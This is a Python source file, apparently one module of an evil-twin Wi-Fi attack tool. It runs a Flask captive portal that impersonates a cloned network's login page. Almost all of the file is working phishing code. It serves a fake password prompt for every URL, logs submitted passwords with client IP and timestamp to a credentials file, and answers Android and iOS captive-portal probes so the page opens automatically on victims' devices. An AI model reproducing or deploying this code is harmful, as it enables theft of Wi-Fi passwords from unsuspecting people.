"""
Captive portal: fake "re-enter your Wi-Fi password" page for the cloned
SSID, writes anything submitted to CREDS_FILE, and answers the OS captive
portal probes so the login page actually pops up on the victim's device.
"""

import datetime
import logging
import os
import threading

import flask.cli
from flask import Flask, request, redirect, render_template, url_for
from werkzeug.serving import make_server

from common import config

TEMPLATE_DIR = os.path.join(os.path.dirname(__file__), "templates")


def build_app(ssid):
    """Build the Flask app that serves the fake login page for the cloned SSID."""
    app = Flask(__name__, template_folder=TEMPLATE_DIR)
    app.config["TARGET_SSID"] = ssid

    @app.route("/", defaults={"path": ""})
    @app.route("/<path:path>")
    def catch_all(path):
        """Any URL the victim's browser requests gets the login page."""
        return render_template("login.html", ssid=app.config["TARGET_SSID"])

    @app.route("/login", methods=["POST"])
    def login():
        """Append the submitted password to CREDS_FILE and show the success page."""
        password = request.form.get("password", "")
        client_ip = request.remote_addr
        timestamp = datetime.datetime.now().isoformat(timespec="seconds")
        line = f"{timestamp} | {client_ip} | {app.config['TARGET_SSID']} | {password}\n"
        with open(config.CREDS_FILE, "a") as f:
            f.write(line)
        return render_template("success.html")

    @app.route("/generate_204")
    def generate_204():
        """
        Android's captive-portal probe - a plain 204 means real internet,
        anything else pops the sign-in prompt. Tested on an actual Android
        phone: a redirect here is what reliably auto-launches the sign-in
        browser, a plain 200 with the login page directly just left it
        showing "no internet" without opening anything.
        """
        return redirect(url_for("catch_all", path=""))

    @app.route("/hotspot-detect.html")
    def hotspot_detect():
        """Same idea as generate_204, but the URL iOS/macOS probes instead."""
        return render_template("login.html", ssid=app.config["TARGET_SSID"])

    return app


class PortalServer:
    """
    Runs the portal in a background thread with a real .stop(). Flask's
    app.run() has no clean shutdown from another thread, so this uses
    werkzeug's make_server() directly to get a server object we can call
    shutdown() on.

    Also mutes werkzeug's request logging and the Flask startup banner -
    both print straight to stdout and clash with the menu's input() prompt
    on the same terminal otherwise.
    """

    def __init__(self, ssid, host=config.AP_IP, port=80):
        logging.getLogger("werkzeug").setLevel(logging.ERROR)
        flask.cli.show_server_banner = lambda *args, **kwargs: None
        app = build_app(ssid)
        self.server = make_server(host, port, app, threaded=True)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    def start(self):
        """Start serving in the background thread."""
        self.thread.start()

    def stop(self):
        """Shut the server down and wait for its thread to exit."""
        self.server.shutdown()
        self.thread.join(timeout=5)
